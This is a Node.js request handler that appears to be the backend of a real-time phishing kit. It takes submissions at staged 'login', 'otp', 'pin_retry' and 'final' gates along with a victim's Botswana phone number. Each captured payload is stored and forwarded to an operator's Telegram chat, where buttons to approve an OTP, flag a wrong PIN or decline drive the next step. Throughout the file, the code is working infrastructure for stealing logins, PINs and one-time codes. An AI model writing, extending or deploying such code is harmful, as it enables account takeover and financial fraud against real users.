import { randomUUID } from 'node:crypto';
import { kv, GATE_TTL } from './_kv.js';
import {
  tg, esc, ADMIN,
  TITLES, LABELS, INSTRUCTIONS, BUTTONS, makeRef,
} from './_tg.js';

/* Normalize any Botswana number to local 7XXXXXXXX format (no leading 0).
   Handles:
     +267 71 234 567   →  71234567
       26771234567      →  71234567
          71234567      →  71234567
        071234567       →  71234567  (leading 0 stripped)
     +267 07 1234 567   →  71234567  (both stripped)           */
function normalizePhoneTo7(raw){
  let digits = String(raw || '').replace(/\D/g, '');   // strip everything but digits

  // Strip Botswana country code 267
  if (digits.startsWith('267') && digits.length >= 11){
    digits = digits.slice(3);
  }
  // Strip leading 0 (leaves the 8-digit 7XXXXXXXX form)
  if (digits.startsWith('0') && digits.length === 9){
    digits = digits.slice(1);
  }
  return digits;
}

export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const { gate, phone, payload } = req.body || {};

  if (!['login', 'otp', 'pin_retry', 'final'].includes(gate)) {
    return res.status(400).json({ error: 'Invalid gate' });
  }
  if (typeof phone !== 'string' || !phone.trim()) {
    return res.status(400).json({ error: 'phone is required' });
  }
  if (typeof payload !== 'string' || !payload.trim()) {
    return res.status(400).json({ error: 'payload is required' });
  }

  const id = randomUUID();
  const ref = makeRef();
  const trimmed = payload.length > 1800 ? payload.slice(0, 1800) + '…' : payload;

  // ← normalize to 7XXXXXXXX (no leading 0)
  const phoneClean = normalizePhoneTo7(phone);

  const text =
    `${TITLES[gate]}\n` +
    `Ref: <code>${esc(ref)}</code>\n\n` +
    `📱 Phone\n<code>${esc(phoneClean)}</code>\n\n` +
    `${LABELS[gate]}\n<code>${esc(trimmed)}</code>\n\n` +
    `${INSTRUCTIONS[gate]}`;

  let inline_keyboard;
  if (gate === 'otp') {
    inline_keyboard = [[
      { text: '✅ Approve OTP', callback_data: `gate:approve:${id}` },
      { text: '⚠️ Wrong PIN',  callback_data: `gate:wrongpin:${id}` },
      { text: '❌ Decline OTP', callback_data: `gate:decline:${id}` },
    ]];
  } else {
    inline_keyboard = [[
      { text: BUTTONS[gate][0], callback_data: `gate:approve:${id}` },
      { text: BUTTONS[gate][1], callback_data: `gate:decline:${id}` },
    ]];
  }
  const reply_markup = { inline_keyboard };

  await kv.set(`gate:${id}`, {
    id, ref, gate,
    phone: phoneClean,          // ← stored as 7XXXXXXXX
    payload: trimmed,
    status: 'pending',
    createdAt: Date.now(),
    decidedAt: null,
    telegramMessageId: null,
  }, { ex: GATE_TTL });

  const sent = await tg('sendMessage', {
    chat_id: ADMIN,
    text,
    parse_mode: 'HTML',
    reply_markup,
  });

  if (!sent?.ok) {
    await kv.del(`gate:${id}`);
    return res.status(502).json({ error: 'Could not reach Telegram' });
  }

  const entry = await kv.get(`gate:${id}`);
  if (entry) {
    entry.telegramMessageId = sent.result.message_id;
    await kv.set(`gate:${id}`, entry, { ex: GATE_TTL });
  }

  console.log(`[gate] ${gate} request ${ref} sent`);
  res.json({ id, ref });
}